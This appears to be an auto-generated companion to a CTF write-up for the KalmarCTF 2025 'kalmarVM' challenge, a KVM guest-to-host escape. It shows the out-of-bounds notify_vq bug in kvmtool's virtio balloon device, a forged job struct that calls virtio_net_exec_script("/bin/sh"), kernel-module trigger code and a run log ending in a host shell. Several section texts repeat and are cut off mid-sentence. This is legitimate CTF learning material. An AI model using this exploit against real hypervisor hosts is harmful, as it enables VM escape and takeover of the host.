# kalmarVM

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FD7C4F8ADDABA938`
> Repository: CUCTF/ctf-writeups
> Original path: kalmarctf-2025/pwn/kalmarvm/README.md
> Source: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/kalmarctf-2025/pwn/kalmarvm/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Kalmarctf 2025
**Difficulty:** 

## Description

This challenge provides root access to a Linux VM, managed by a Linux host. The challenge is to escape the VM, and get code execution on the Linux host via a real vulnerability in the kvmtool virtio-pci interface. The vulnerability is a guest-controlled, out-of-bounds read which allows arbitrary code execution in the host lkvm process. Challenge Artifacts: chall/bzImage: A compiled 6.13.4 Linux Kernel, used as the guest OS chall/initramfs.cpio.gz: A minimal RAM disk image used for the guest VM lkvm-static: A statically compiled version of the kvmtool source, on commit e48563f5c4a48fe6 run.sh: A wrapper script for the Linux host that launches a new guest VM using lkvm when a connection arrives. docker-compose.yml, Dockerfile, and Dockerfile.build: Docker environment scripts used to build and launch the challenge Solution Artifacts: solve.py: Python script that builds and delivers payload

## Concept

This challenge provides root access to a Linux VM, managed by a Linux host. The challenge is to escape the VM, and get code execution on the Linux host via a real vulnerability in the kvmtool virtio-pci interface. The vulnerability is a guest-controlled, out-of-bounds read which allows arbitrary code execution in the host lkvm process. Challenge Artifacts: chall/bzImage: A compiled 6.13.4 Linux Kernel, used as the guest OS chall/initramfs.cpio.gz: A minimal RAM disk image used for the guest VM lkvm-static: A statically compiled version of the kvmtool source, on commit e48563f5c4a48fe6 run.sh: A wrapper script for the Linux host that launches a new guest VM using lkvm when a connection arrives. docker-compose.yml, Dockerfile, and Dockerfile.build: Docker environment scripts used to build and launch the challenge Solution Artifacts: solve.py: Python script that builds and delivers payload

## Objective

Reproduce the documented solution for kalmarVM and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Context
- Context (command 2)
- Details
- Details (command 2)

## Tools

python, checksec, docker

## Phases

### analysis: Context

The kalmarVM authors provide root access to a guest Linux VM, managed by a Linux host using KVM as a hypervisor and kvmtool as a VMM. With root access, we have full control over the guest OS, including loading arbitrary kernel code. The guest doesn't have any networking interface, and our only interaction is via a TCP connection to the host, piped into the VMM's virtio console. The host runs the guest VM with a compiled 6.13.4 Linux Kernel, a basic RAM disk, and three virtio devices: number gene

```bash
./lkvm-static run \
	-c 1 \
	-m 128 \
	-k ./bzImage \
	-i ./initramfs.cpio.gz \
	--rng \
	--console virtio \
	--balloon
```

### analysis: Context (command 2)

The kalmarVM authors provide root access to a guest Linux VM, managed by a Linux host using KVM as a hypervisor and kvmtool as a VMM. With root access, we have full control over the guest OS, including loading arbitrary kernel code. The guest doesn't have any networking interface, and our only interaction is via a TCP connection to the host, piped into the VMM's virtio console. The host runs the guest VM with a compiled 6.13.4 Linux Kernel, a basic RAM disk, and three virtio devices: number gene

```bash
checksec chall/lkvm-static
Arch:   	amd64-64-little
RELRO:  	Partial RELRO
Stack:  	Canary found
NX:     	NX enabled
PIE:    	No PIE (0x400000)
Stripped:   No
```

### analysis: Details

The vulnerable notify_vq function shown below is usually called (via a chain originating with an mmio callback) to allow the virtual machine manager to execute some host-side emulation code whenever a guest driver 'kicks' the host by writing to a dedicated memory-mapped I/O region in the guest physical address (GPA) space. In order to identify which 'virtual queue' in guest memory the host has been asked to examine, this callback reads a 32-bit index vq from the guest-controlled mmio region. In

```c
static int notify_vq(struct kvm *kvm, void *dev, u32 vq)
{
	struct bln_dev *bdev = dev;

	thread_pool__do_job(&bdev->jobs[vq]); /* line 235 */

	return 0;
}
```

### analysis: Details (command 2)

The vulnerable notify_vq function shown below is usually called (via a chain originating with an mmio callback) to allow the virtual machine manager to execute some host-side emulation code whenever a guest driver 'kicks' the host by writing to a dedicated memory-mapped I/O region in the guest physical address (GPA) space. In order to identify which 'virtual queue' in guest memory the host has been asked to examine, this callback reads a 32-bit index vq from the guest-controlled mmio region. In

```c
sizeof(struct thread_pool__job)*0xFFFFFFFF = 0x57FFFFFFA8
```

### analysis: 2. Construct Malicious Job in Guest Virtual Memory

The first stage of the VM escape is constructing the struct thread_pooljob payload in guest virtual (kernel) memory. This payload should, if passed as a parameter to the lkvm thread_pooldo_job function, convert the lkvm process into a remote shell. The later delivery mechanism will copy our payload bytes to the stats element of the global static struct bln_dev bdev structure in the lkvm host address space. The stats array is normally used to allow the guest balloon driver to report guest memory

```c
struct bln_dev {
	struct list_head	list;
	struct virtio_device	vdev;

	/* virtio queue */
	struct virt_queue	vqs[NUM_VIRT_QUEUES];
	struct thread_pool__job	jobs[NUM_VIRT_QUEUES];

	// offset of stats into struct bln_dev: 0x268
	struct virtio_balloon_stat stats[VIRTIO_BALLOON_S_NR];
	struct virtio_balloon_stat *cur_stat;
	u32        	cur_stat_head;
	u16        	stat_count;
	int        	stat_waitfd;

	struct virtio_balloon_config config;
};

// &bdev = 0x052E960
static struct bln_dev bdev;
```

### analysis: 2. Construct Malicious Job in Guest Virtual Memory (command 2)

The first stage of the VM escape is constructing the struct thread_pooljob payload in guest virtual (kernel) memory. This payload should, if passed as a parameter to the lkvm thread_pooldo_job function, convert the lkvm process into a remote shell. The later delivery mechanism will copy our payload bytes to the stats element of the global static struct bln_dev bdev structure in the lkvm host address space. The stats array is normally used to allow the guest balloon driver to report guest memory

```c
typedef void (*kvm_thread_callback_fn_t)(void *kvm, void *data);

// Mirrors struct thread_pool__job struct from kvmtool, with additional 8 bytes for "/bin/sh"
struct thread_pool__job
{
	kvm_thread_callback_fn_t callback; 		// Function pointer: virtio_net_exec_script(char *script, char *tag)	[8 bytes]
	void *kvm;                           	// First argument: pointer to arg_str that holds "/bin/sh"             	[8 bytes]
	void *data;                           	// Second argument: NULL                                             	[8 bytes]       	 

	int signalcount;                   		// Threads already processing job, set to 0                         	[4 bytes]
	char padding[4];                		// Alignment padding                                                	[4 bytes]
	char mutex[40];                    		// Job mutex, must start in unlocked state                             	[40 bytes]

	struct list_head queue;         		// List entry for job queue, point to ourselves to keep valid        	[16 bytes]
    
};    	// Overall 88 bytes

struct job_payload {
	struct thread_pool__job job;
	char arg_str[8];                 		// Additional bytes to store "/bin/sh", pointed to by job.kvm        	[8 bytes]
};	// Overall 96 bytes
```

### analysis: 4. Trigger Out-of-Bounds Read

Compared to the previous steps, the final trigger is fairly simple. We again will use the virtqueue interface, but since we are only interested in executing the notify_vq function (triggered when a vq is 'kicked') with an out-of-bounds u32 vq parameter, we don't need to actually construct a vring. Instead, we simply write to the special mmio config region with the maximum expected vq value plus 1, since the stats array sits directly after the jobs array in the struct bln_dev structure: When this

```c
// Trigger the VM escape by overflowing the expected vq number
static int trigger_escape(void)
{
	volatile void *mmio_base = ioremap(KVM_PCI_MMIO_AREA, PAGE_SIZE);

	*(volatile uint16_t *)(mmio_base + VPCI_CFG_NOTIFY_START) = VIRTIO_BALLOON_VQ_STATS + 1;

	iounmap((void *)mmio_base);

	printk(KERN_INFO "[ESCAPEMOD] sent escape!\n");
    
	return 0;
}
```

### analysis: 4. Trigger Out-of-Bounds Read (command 2)

Compared to the previous steps, the final trigger is fairly simple. We again will use the virtqueue interface, but since we are only interested in executing the notify_vq function (triggered when a vq is 'kicked') with an out-of-bounds u32 vq parameter, we don't need to actually construct a vring. Instead, we simply write to the special mmio config region with the maximum expected vq value plus 1, since the stats array sits directly after the jobs array in the struct bln_dev structure: When this

```c
virtio_net_exec_script("/bin/sh", NULL)
```

### analysis: Configuration Notes

To launch a local instance of the challenge, use the provided docker compose script: Then, in a separate shell launch the solve.py script, which should handle all compilation and transmission:

```bash
cd chall/
docker compose up
```

### analysis: Configuration Notes (command 2)

To launch a local instance of the challenge, use the provided docker compose script: Then, in a separate shell launch the solve.py script, which should handle all compilation and transmission:

```bash
python3 solve.py
make -C linux-skel/

make -C payload_module/

Press Enter to start remote...
[+] Opening connection to localhost on port 1337: Done
Press Enter to transmit payload...
Transmitting 61 commands...
Transmitting payload: 100%|███████████████████████████████████████████████████████████████████████████████████████████████████████| 61/61 [00:02<00:00, 23.51it/s]
Press Enter to insert module...
[*] Switching to interactive mode
 insmod /root/escape_mod.ko
[	5.615264] escape_mod: loading out-of-tree module taints kernel.
[	5.615700] [ESCAPEMOD] Loading module
[	5.617574] [ESCAPEMOD] sent stats buffer
[	5.617695] Virtio PCI Common Config:
[	5.617778]   device_feature_select: 0x00000001
[	5.617892]   device_feature: 0x00000001
[	5.617982]   guest_feature_select: 0x00000001
[	5.618081]   guest_feature: 0x00000001
[	5.618147]   msix_config: 0x0000
[	5.618211]   num_queues: 0x0003
[	5.618276]   device_status: 0x0f
[	5.618355]   config_generation: 0x00
[	5.618414]
[	5.618414] VQ Specific:
[	5.618489]   queue_select: 0x0002
[	5.618588]   queue_size: 0x0080
[	5.618655]   queue_msix_vector: 0xffff
[	5.618732]   queue_enable: 0x0001
[	5.618816]   queue_notify_off: 0x0002
[	5.618911]   queue_desc: 0x000000000207c000
[	5.619012]   queue_avail: 0x000000000207d000
[	5.619104]   queue_used: 0x000000000207e000
[	5.619195] [ESCAPEMOD] sent escape
[	5.619317] [ESCAPEMOD] Attempted escape
~ # $ ls
bin  	flag-<REDACTED_HASH>.txt  lkvm-static  root	sys
boot 	home                                   	media    	run 	tmp
bzImage  initramfs.cpio.gz                      	mnt      	run.sh  usr
dev  	lib                                    	opt      	sbin	var
etc  	lib64                                  	proc     	srv
cat flag-*.txt
<REDACTED_FLAG>
$
```

## Source

- Repository: `CUCTF/ctf-writeups`
- Path: `kalmarctf-2025/pwn/kalmarvm/README.md`
- Commit: `735ab9bae56924b6ef14323a8f57b96076d0c19c`
- URL: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/kalmarctf-2025/pwn/kalmarvm/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
